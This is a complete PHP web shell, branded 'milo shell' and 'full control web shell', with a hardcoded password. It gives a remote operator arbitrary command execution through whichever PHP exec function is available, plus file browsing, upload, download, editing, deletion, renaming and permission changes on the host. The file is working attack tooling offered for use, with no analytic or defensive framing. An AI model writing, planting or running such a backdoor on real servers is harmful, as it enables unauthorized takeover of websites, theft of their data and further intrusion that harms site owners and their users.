<?php
// ============================================================
// ultimate filemanager v2 — full control web shell
// ?pwd=0xmilo5
// Built by ☠ SYSTEM BREACHED ☠ — ◥꧁ SHΔDØW HΛCKΞR ꧂◤
// ============================================================

$password = '0xmilo5';

if (!isset($_GET['pwd']) || !hash_equals($password, (string)$_GET['pwd'])) {
    die('@miloanakkecil');
}

@ini_set('display_errors', '0');
@error_reporting(E_ALL);
@set_time_limit(0);

function h($s) { return htmlspecialchars((string)$s, ENT_QUOTES, 'UTF-8'); }

function norm($path) {
    $path = str_replace('\\', '/', (string)$path);
    if ($path === '' || $path === false) $path = '.';
    // collapse .. safely without escaping configured root when root is set
    $parts = [];
    foreach (explode('/', $path) as $seg) {
        if ($seg === '' || $seg === '.') continue;
        if ($seg === '..') { array_pop($parts); continue; }
        $parts[] = $seg;
    }
    return ($path[0] === '/') ? '/' . implode('/', $parts) : (implode('/', $parts) ?: '.');
}

$root = isset($_GET['root']) && $_GET['root'] !== ''
    ? norm($_GET['root'])
    : norm(isset($_SERVER['DOCUMENT_ROOT']) && $_SERVER['DOCUMENT_ROOT'] ? $_SERVER['DOCUMENT_ROOT'] : '.');
$cwd  = isset($_GET['dir']) && $_GET['dir'] !== '' ? norm($_GET['dir']) : $root;

// clamp cwd inside root
if (strpos($cwd, $root) !== 0 && $root !== '/') $cwd = $root;

$pwdParam = h($_GET['pwd']);
$baseUrl  = '?' . 'pwd=' . $pwdParam . '&root=' . h($root);

function relPath($path, $root) {
    $path = str_replace('\\', '/', $path);
    if ($root !== '/' && strpos($path, $root) === 0) {
        $r = substr($path, strlen($root));
        return $r === '' ? '/' : $r;
    }
    return $path;
}

function humanSize($bytes) {
    if ($bytes < 0) return '—';
    $u = ['B','K','M','G','T'];
    $i = 0; $b = (float)$bytes;
    while ($b >= 1024 && $i < 4) { $b /= 1024; $i++; }
    return ($i ? number_format($b, 2) : $bytes) . ' ' . $u[$i];
}

function canExec() {
    foreach (['system','exec','shell_exec','passthru','popen','proc_open'] as $f)
        if (function_exists($f)) return $f;
    return null;
}

function runCmd($cmd) {
    $f = canExec();
    if (!$f) return "no exec function available\n";
    ob_start();
    switch ($f) {
        case 'system': system($cmd); break;
        case 'exec':   exec($cmd, $o); echo implode("\n", $o); break;
        case 'shell_exec': echo shell_exec($cmd); break;
        case 'passthru': passthru($cmd); break;
        case 'popen':
            $h = popen($cmd, 'r');
            if ($h) { while (!feof($h)) echo fread($h, 4096); pclose($h); }
            break;
        case 'proc_open':
            $p = proc_open($cmd, [1=>['pipe','w'],2=>['pipe','w']], $pipes);
            if (is_resource($p)) {
                echo stream_get_contents($pipes[1]) . stream_get_contents($pipes[2]);
                fclose($pipes[1]); fclose($pipes[2]); proc_close($p);
            }
            break;
    }
    return ob_get_clean();
}

$action = $_GET['action'] ?? '';
$file   = isset($_GET['file']) ? norm($_GET['file']) : '';
$msg    = '';

// ---- actions ----
if ($action === 'upload' && isset($_FILES['file'])) {
    $name = basename($_FILES['file']['name']);
    $dest = rtrim($cwd, '/') . '/' . $name;
    $msg = @move_uploaded_file($_FILES['file']['tmp_name'], $dest)
        ? ['ok', "uploaded → $dest"] : ['err', 'upload failed'];
}
if ($action === 'delete' && $file !== '') {
    $ok = is_dir($file) ? @rmdir($file) : @unlink($file);
    $msg = $ok ? ['ok', "deleted → $file"] : ['err', 'delete failed'];
}
if ($action === 'mkdir' && isset($_POST['name']) && $_POST['name'] !== '') {
    $p = rtrim($cwd, '/') . '/' . basename($_POST['name']);
    $msg = @mkdir($p, 0755) ? ['ok', "mkdir → $p"] : ['err', 'mkdir failed'];
}
if ($action === 'newfile' && isset($_POST['name']) && $_POST['name'] !== '') {
    $p = rtrim($cwd, '/') . '/' . basename($_POST['name']);
    $msg = @file_put_contents($p, '') !== false ? ['ok', "newfile → $p"] : ['err', 'create failed'];
}
if ($action === 'rename' && $file !== '' && isset($_POST['newname']) && $_POST['newname'] !== '') {
    $np = rtrim(dirname($file), '/') . '/' . basename($_POST['newname']);
    $msg = @rename($file, $np) ? ['ok', "renamed → $np"] : ['err', 'rename failed'];
}
if ($action === 'save' && $file !== '' && isset($_POST['content'])) {
    $msg = @file_put_contents($file, $_POST['content']) !== false
        ? ['ok', "saved → $file"] : ['err', 'save failed'];
}
if ($action === 'chmod' && $file !== '' && isset($_POST['mode'])) {
    $mode = intval($_POST['mode'], 8);
    $msg = @chmod($file, $mode) ? ['ok', sprintf("chmod %o → %s", $mode, $file)] : ['err', 'chmod failed'];
}
if ($action === 'download' && $file !== '' && is_file($file)) {
    header('Content-Description: File Transfer');
    header('Content-Type: application/octet-stream');
    header('Content-Disposition: attachment; filename="' . basename($file) . '"');
    header('Content-Length: ' . filesize($file));
    readfile($file);
    exit;
}
if ($action === 'cmd' && isset($_POST['cmd'])) {
    $out = runCmd($_POST['cmd']);
}

// ---- editor preload ----
$editorContent = '';
$editorMtime   = '';
if ($action === 'edit' && $file !== '' && is_file($file)) {
    $editorContent = (string)@file_get_contents($file);
    $editorMtime   = date('Y-m-d H:i:s', @filemtime($file));
}

// ---- directory listing data ----
$items = [];
if (is_dir($cwd)) {
    foreach (@scandir($cwd) as $n) {
        if ($n === '.' || $n === '..') continue;
        $p = rtrim($cwd, '/') . '/' . $n;
        $items[] = [
            'name' => $n,
            'path' => $p,
            'dir'  => is_dir($p),
            'size' => is_file($p) ? @filesize($p) : null,
            'time' => @filemtime($p),
            'perm' => @substr(sprintf('%o', @fileperms($p)), -4),
        ];
    }
    usort($items, fn($a,$b) => ($b['dir'] <=> $a['dir']) ?: strcasecmp($a['name'], $b['name']));
}

$crumbs = [];
$walk = $root === '/' ? '' : $root;
foreach (explode('/', trim(relPath($cwd, $root), '/')) as $seg) {
    if ($seg === '') continue;
    $walk = rtrim($walk, '/') . '/' . $seg;
    $crumbs[] = ['name' => $seg, 'path' => $walk];
}

$execFn = canExec();
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>milo shell</title>
<style>
:root { --bg:#0b0f10; --panel:#12181a; --line:#1f2a2d; --fg:#c8ffea; --dim:#6f8f88; --acc:#39ff9e; --warn:#ff5577; }
* { box-sizing: border-box; }
body { margin:0; font:13px/1.5 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace; background:var(--bg); color:var(--fg); }
header { padding:10px 16px; border-bottom:1px solid var(--line); display:flex; align-items:center; gap:12px; background:var(--panel); }
header h1 { margin:0; font-size:14px; letter-spacing:.12em; color:var(--acc); text-transform:uppercase; }
nav.tabs { display:flex; gap:6px; margin-left:auto; }
nav.tabs a { padding:5px 10px; border:1px solid var(--line); border-radius:4px; color:var(--fg); text-decoration:none; font-size:12px; }
nav.tabs a.on, nav.tabs a:hover { background:var(--acc); color:#001; border-color:var(--acc); }
.crumbs { padding:8px 16px; border-bottom:1px solid var(--line); color:var(--dim); font-size:12px; }
.crumbs a { color:var(--fg); text-decoration:none; }
.crumbs a:hover { color:var(--acc); }
main { padding:16px; }
.msg { padding:8px 12px; border-radius:4px; margin-bottom:12px; border:1px solid var(--line); }
.msg.ok { border-color:var(--acc); color:var(--acc); }
.msg.err { border-color:var(--warn); color:var(--warn); }
table { width:100%; border-collapse:collapse; }
th, td { text-align:left; padding:6px 10px; border-bottom:1px solid var(--line); font-size:12px; }
th { color:var(--dim); font-weight:600; text-transform:uppercase; letter-spacing:.08em; }
tr:hover td { background:#0f1517; }
td a { color:var(--acc); text-decoration:none; }
td a:hover { text-decoration:underline; }
.icon { color:var(--acc); margin-right:6px; }
.toolbar { display:flex; gap:8px; margin-bottom:12px; flex-wrap:wrap; align-items:center; }
input[type=text], input[type=file], textarea, select {
  background:#0e1416; color:var(--fg); border:1px solid var(--line); border-radius:4px; padding:6px 8px; font:inherit; }
button, input[type=submit] {
  background:var(--acc); color:#001; border:0; padding:6px 12px; border-radius:4px;
  font:inherit; font-weight:600; cursor:pointer; }
button.ghost { background:transparent; color:var(--fg); border:1px solid var(--line); }
.editor-wrap { display:grid; grid-template-columns: 1fr; gap:10px; }
.editor-wrap textarea { width:100%; min-height:60vh; background:#0e1416; color:var(--fg); padding:12px;
  border:1px solid var(--line); border-radius:6px; resize:vertical; font:13px/1.5 ui-monospace,monospace; }
.editor-bar { display:flex; gap:8px; align-items:center; }
.editor-bar .meta { color:var(--dim); font-size:12px; margin-left:auto; }
.terminal-out { background:#000; color:#39ff9e; padding:12px; border-radius:6px; border:1px solid var(--line);
  white-space:pre-wrap; max-height:60vh; overflow:auto; font:12px/1.5 ui-monospace,monospace; }
footer { padding:10px 16px; border-top:1px solid var(--line); color:var(--dim); font-size:11px; }
.inline-form { display:inline; }
.kv { color:var(--dim); font-size:11px; }
.rootbar { display:flex; gap:8px; align-items:center; padding:8px 16px; border-bottom:1px solid var(--line); }
.rootbar input[type=text] { flex:1; }
</style>
</head>
<body>
<header>
  <h1>▌ milo shell</h1>
  <nav class="tabs">
    <a class="<?= $action===''?'on':'' ?>" href="<?= $baseUrl ?>&dir=<?= h($cwd) ?>">files</a>
    <a class="<?= $action==='edit'?'on':'' ?>" href="<?= $baseUrl ?>&action=edit&file=<?= h($cwd) ?>">editor</a>
    <a class="<?= $action==='cmd'?'on':'' ?>"  href="<?= $baseUrl ?>&action=cmd&dir=<?= h($cwd) ?>">cmd</a>
    <a class="<?= $action==='upload'?'on':'' ?>" href="<?= $baseUrl ?>&action=upload&dir=<?= h($cwd) ?>">upload</a>
  </nav>
</header>

<div class="rootbar">
  <form method="GET" style="display:flex; gap:8px; flex:1;">
    <input type="hidden" name="pwd" value="<?= $pwdParam ?>">
    <span class="kv">root</span>
    <input type="text" name="root" value="<?= h($root) ?>">
    <span class="kv">cwd</span>
    <input type="text" name="dir" value="<?= h($cwd) ?>">
    <button type="submit">go</button>
  </form>
</div>

<div class="crumbs">
  <a href="<?= $baseUrl ?>&dir=<?= h($root) ?>"><?= h($root) ?></a>
  <?php foreach ($crumbs as $c): ?>
    / <a href="<?= $baseUrl ?>&dir=<?= h($c['path']) ?>"><?= h($c['name']) ?></a>
  <?php endforeach; ?>
  <span style="float:right;" class="kv">exec: <?= $execFn ? h($execFn) : 'none' ?></span>
</div>

<main>
<?php if ($msg): ?>
  <div class="msg <?= h($msg[0]) ?>"><?= h($msg[1]) ?></div>
<?php endif; ?>

<?php if ($action === 'edit'): ?>
  <?php if ($file === '' || !is_file($file)): ?>
    <div class="msg err">no file selected</div>
  <?php else: ?>
    <div class="editor-bar" style="margin-bottom:10px;">
      <span class="kv">file: <?= h($file) ?></span>
      <span class="meta"><?= h($editorMtime) ?> · <?= h(humanSize(@filesize($file))) ?></span>
    </div>
    <form method="POST" action="<?= $baseUrl ?>&action=save&file=<?= h($file) ?>">
      <textarea name="content" spellcheck="false"><?= h($editorContent) ?></textarea>
      <div class="toolbar" style="margin-top:10px;">
        <button type="submit">save</button>
        <a class="ghost" style="padding:6px 12px;border:1px solid var(--line);border-radius:4px;color:var(--fg);text-decoration:none;"
           href="<?= $baseUrl ?>&action=download&file=<?= h($file) ?>">download</a>
        <a class="ghost" style="padding:6px 12px;border:1px solid var(--line);border-radius:4px;color:var(--fg);text-decoration:none;"
           href="<?= $baseUrl ?>&dir=<?= h(dirname($file)) ?>">back</a>
      </div>
    </form>
  <?php endif; ?>

<?php elseif ($action === 'cmd'): ?>
  <form method="POST" action="<?= $baseUrl ?>&action=cmd&dir=<?= h($cwd) ?>" class="toolbar">
    <input type="text" name="cmd" placeholder="command…" value="<?= h($_POST['cmd'] ?? '') ?>" style="flex:1;">
    <button type="submit">run</button>
  </form>
  <?php if (isset($_POST['cmd'])): ?>
    <div class="terminal-out"><?= h($out) ?></div>
  <?php endif; ?>
  <div class="kv" style="margin-top:10px;">cwd: <?= h($cwd) ?> · exec: <?= $execFn ? h($execFn) : 'none' ?></div>

<?php elseif ($action === 'upload'): ?>
  <form method="POST" action="<?= $baseUrl ?>&action=upload&dir=<?= h($cwd) ?>" enctype="multipart/form-data" class="toolbar">
    <input type="file" name="file" required>
    <button type="submit">upload → <?= h($cwd) ?></button>
  </form>

<?php else: ?>
  <div class="toolbar">
    <form method="POST" action="<?= $baseUrl ?>&action=mkdir&dir=<?= h($cwd) ?>" class="inline-form">
      <input type="text" name="name" placeholder="new folder…" required>
      <button type="submit">mkdir</button>
    </form>
    <form method="POST" action="<?= $baseUrl ?>&action=newfile&dir=<?= h($cwd) ?>" class="inline-form">
      <input type="text" name="name" placeholder="new file…" required>
      <button type="submit">new file</button>
    </form>
    <button class="ghost" onclick="document.getElementById('editorJump').style.display='flex'">open file path…</button>
  </div>

  <form id="editorJump" method="GET" style="display:none; gap:8px; margin-bottom:12px;">
    <input type="hidden" name="pwd" value="<?= $pwdParam ?>">
    <input type="hidden" name="root" value="<?= h($root) ?>">
    <input type="hidden" name="action" value="edit">
    <input type="text" name="file" placeholder="/abs/path/to/file" style="flex:1;" required>
    <button type="submit">edit</button>
  </form>

  <table>
    <thead>
      <tr>
        <th>name</th><th>size</th><th>mode</th><th>modified</th><th>actions</th>
      </tr>
    </thead>
    <tbody>
    <?php if (!count($items)): ?>
      <tr><td colspan="5" class="kv">empty</td></tr>
    <?php endif; ?>
    <?php foreach ($items as $it): ?>
      <tr>
        <td>
          <?php if ($it['dir']): ?>
            <span class="icon">▸</span>
            <a href="<?= $baseUrl ?>&dir=<?= h($it['path']) ?>"><?= h($it['name']) ?>/</a>
          <?php else: ?>
            <span class="icon">·</span>
            <a href="<?= $baseUrl ?>&action=edit&file=<?= h($it['path']) ?>"><?= h($it['name']) ?></a>
          <?php endif; ?>
        </td>
        <td><?= $it['dir'] ? '<span class="kv">DIR</span>' : h(humanSize($it['size'])) ?></td>
        <td class="kv"><?= h($it['perm']) ?></td>
        <td class="kv"><?= $it['time'] ? date('Y-m-d H:i:s', $it['time']) : '—' ?></td>
        <td>
          <?php if (!$it['dir']): ?>
            <a href="<?= $baseUrl ?>&action=edit&file=<?= h($it['path']) ?>">edit</a> ·
            <a href="<?= $baseUrl ?>&action=download&file=<?= h($it['path']) ?>">get</a> ·
          <?php endif; ?>
          <a href="<?= $baseUrl ?>&action=delete&file=<?= h($it['path']) ?>"
             onclick="return confirm('delete <?= h($it['name']) ?>?')">del</a> ·
          <a href="<?= $baseUrl ?>&action=rename&file=<?= h($it['path']) ?>">ren</a> ·
          <a href="<?= $baseUrl ?>&action=chmod&file=<?= h($it['path']) ?>">chmod</a>
        </td>
      </tr>
    <?php endforeach; ?>
    </tbody>
  </table>
<?php endif; ?>

<?php if ($action === 'rename' && $file !== ''): ?>
  <hr style="border-color:var(--line); margin:16px 0;">
  <h3 style="color:var(--acc); font-size:12px; text-transform:uppercase;">rename → <?= h($file) ?></h3>
  <form method="POST" action="<?= $baseUrl ?>&action=rename&file=<?= h($file) ?>">
    <input type="text" name="newname" value="<?= h(basename($file)) ?>" required>
    <button type="submit">rename</button>
  </form>
<?php endif; ?>

<?php if ($action === 'chmod' && $file !== ''): ?>
  <hr style="border-color:var(--line); margin:16px 0;">
  <h3 style="color:var(--acc); font-size:12px; text-transform:uppercase;">chmod → <?= h($file) ?></h3>
  <form method="POST" action="<?= $baseUrl ?>&action=chmod&file=<?= h($file) ?>">
    <input type="text" name="mode" placeholder="0755" required>
    <button type="submit">chmod</button>
  </form>
<?php endif; ?>
</main>

<footer>
  milo shell
</footer>
</body>
</html>